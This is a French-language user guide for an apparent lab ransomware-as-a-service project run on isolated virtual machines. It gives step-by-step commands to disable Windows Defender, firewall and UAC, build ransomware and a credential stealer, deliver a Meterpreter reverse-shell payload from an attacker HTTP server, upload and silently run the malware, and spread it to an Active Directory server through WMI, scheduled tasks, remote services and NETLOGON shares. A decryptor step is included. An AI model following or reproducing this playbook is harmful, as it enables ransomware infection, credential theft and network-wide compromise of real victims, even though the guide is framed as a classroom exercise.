# Guide d'utilisation — M1CYBER RaaS

## Table des matières

1. [Prérequis](#prérequis)
2. [Installation](#installation)
3. [Configuration réseau](#configuration-réseau)
4. [Compilation](#compilation)
5. [Lancement de l'attaque](#lancement-de-lattaque)
6. [Déploiement via Meterpreter](#déploiement-via-meterpreter)
7. [Vérification des résultats](#vérification-des-résultats)
8. [Propagation vers le serveur AD](#propagation-vers-le-serveur-ad)
9. [Restauration](#restauration)
10. [Dépannage](#dépannage)

---

## Prérequis

### Kali Linux (attaquant)

| Composant | Installation |
|-----------|-------------|
| Mono C# Compiler | `sudo apt install mono-mcs` |
| Metasploit | Préinstallé sur Kali |
| Python 3 | Préinstallé |
| Git | `sudo apt install git` |

### Windows 10 (victime)

- Windows 10 Pro/Enterprise
- **Aucun logiciel requis** (les .exe sont autonomes)
- Defender désactivé : `Set-MpPreference -DisableRealtimeMonitoring $true`
- Firewall désactivé : `netsh advfirewall set allprofiles state off`
- UAC désactivé
- **Snapshot VM obligatoire**

### Windows Server 2019 (cible de propagation)

- AD configuré, DNS, partage de fichiers
- Compte utilisateur avec droits admin sur le serveur
- Defender/Firewall désactivés
- **Snapshot VM obligatoire**

### Réseau

- Interface Host-Only (VMnet1) partagée
- Kali : `192.168.32.130/24`
- Windows 10 : `192.168.32.140/24`
- Windows Server : `192.168.32.150/24`

---

## Installation

```bash
git clone https://github.com/Coq-Unijambiste/M1CS-RaaS.git
cd M1CYBER-RaaS
chmod +x tools/*.sh
sudo apt install mono-mcs
```

---

## Configuration réseau

### Vérifier Kali

```bash
ip addr show eth1
# Doit afficher : inet 192.168.32.130/24
```

### Vérifier la connectivité

```bash
ping 192.168.32.140   # Windows 10
ping 192.168.32.150   # Windows Server
```

---

## Compilation

```bash
./tools/build.sh
```

**Sortie attendue :**

```
============================================================
  M1CYBER RaaS - Build Tool
============================================================

[+] Compiler: Mono C# compiler version 6.14.1.0

  Building Ransomware.exe...
    [+] Ransomware.exe (20K) - PE32 Windows executable
  Building CredentialStealer.exe...
    [+] CredentialStealer.exe (11K) - PE32 Windows executable
  Building Decryptor.exe...
    [+] Decryptor.exe (8K) - PE32 Windows executable
  Building Launcher.exe...
    [+] Launcher.exe (6K) - PE32 Windows executable
  Building SMBPropagation.exe...
    [+] SMBPropagation.exe (16K) - PE32 Windows executable

============================================================
  Build complete!
============================================================
```

---

## Lancement de l'attaque

```bash
./tools/attack.sh
```

Ce script :
1. Génère le payload Meterpreter (`raas_payload.exe`) avec `msfvenom`
2. Démarre un serveur HTTP sur `http://192.168.32.130:8080`
3. Lance le listener Metasploit sur le port 4444

### Transfert du payload vers Windows 10

Sur la VM Windows 10 :
1. Ouvrir Edge
2. Aller sur `http://192.168.32.130:8080`
3. Télécharger `raas_payload.exe`
4. Double-cliquer pour exécuter

Une session Meterpreter doit s'ouvrir sur Kali.

---

## Déploiement via Meterpreter

Dans la session Meterpreter, exécuter les commandes de `./tools/deploy.sh` :

```
meterpreter > mkdir C:\M1CYBER
meterpreter > upload build/Launcher.exe C:\M1CYBER\
meterpreter > upload build/Ransomware.exe C:\M1CYBER\
meterpreter > upload build/CredentialStealer.exe C:\M1CYBER\
meterpreter > upload build/SMBPropagation.exe C:\M1CYBER\
meterpreter > upload build/Decryptor.exe C:\M1CYBER\
meterpreter > execute -f cmd.exe -a "/c C:\M1CYBER\Launcher.exe" -H
```

---

## Vérification des résultats

### Sur Windows 10

```cmd
type C:\Windows\Temp\raas_launcher.log
dir C:\Users\%USERNAME%\*.M1CYBER /s
type C:\Windows\Temp\_log_M1CYBER.json
dir C:\Windows\Temp\_stolen_creds_M1CYBER\
```

### Indicateurs visuels

- Fond d'écran modifié (fond rouge avec message de rançon)
- `LISEZ_MOI.txt` sur le Bureau
- `LISEZ_MOI.txt` dans `C:\Users\Public\Desktop\`
- Fichiers avec extension `.M1CYBER`

---

## Propagation vers le serveur AD

Le `SMBPropagation.exe` tente 6 vecteurs dans l'ordre :

| # | Méthode | Prérequis |
|---|---------|-----------|
| 1 | **WMI + C$** | Admin sur le serveur |
| 2 | **SchTasks SYSTEM** | Admin sur le serveur |
| 3 | **C$ mount direct** | Admin sur le serveur |
| 4 | **Writable shares** | N'importe quel partage accessible en écriture |
| 5 | **Remote service (sc create)** | Accès SCM distant |
| 6 | **NETLOGON/SYSVOL** | Dossier logon scripts accessible |

### Logs de propagation

```cmd
type C:\Windows\Temp\raas_smb_propagation.log
```

### Vérifier l'impact sur le serveur

```cmd
dir C:\Windows\Temp\_M1CYBER_staging\
type C:\Windows\Temp\raas_launcher.log
dir C:\Users\*.M1CYBER /s
```

---

## Restauration

### Déchiffrement automatique

```cmd
C:\M1CYBER\Decryptor.exe
```

Le déchiffreur :
1. Charge la clé AES depuis `C:\Windows\Temp\_key_M1CYBER.dat`
2. Parcourt l'intégralité du profil utilisateur
3. Déchiffre chaque fichier `.M1CYBER`
4. Restaure le fond d'écran
5. Supprime les artefacts

### Restauration par snapshot

Sur l'hyperviseur, restaurer le snapshot VM pris avant le test.

---

## Dépannage

### Aucun fichier chiffré

```cmd
echo test > %USERPROFILE%\Documents\secret.txt
echo test > %USERPROFILE%\Desktop\document.docx
```

Puis relancer `C:\M1CYBER\Ransomware.exe`.

### Session Meterpreter non établie

```bash
# Kali
ss -tlnp | grep 4444
# Vérifier que l'IP dans msfvenom correspond à l'interface Host-Only
```

### Propagation échoue

Vérifier les droits du compte sur le serveur cible :
```cmd
net user Adupont /domain
```

### Fenêtres qui se ferment

Normal — les exécutables sont des apps console. La sortie est dans les fichiers log :
```cmd
type C:\Windows\Temp\raas_launcher.log
```

---
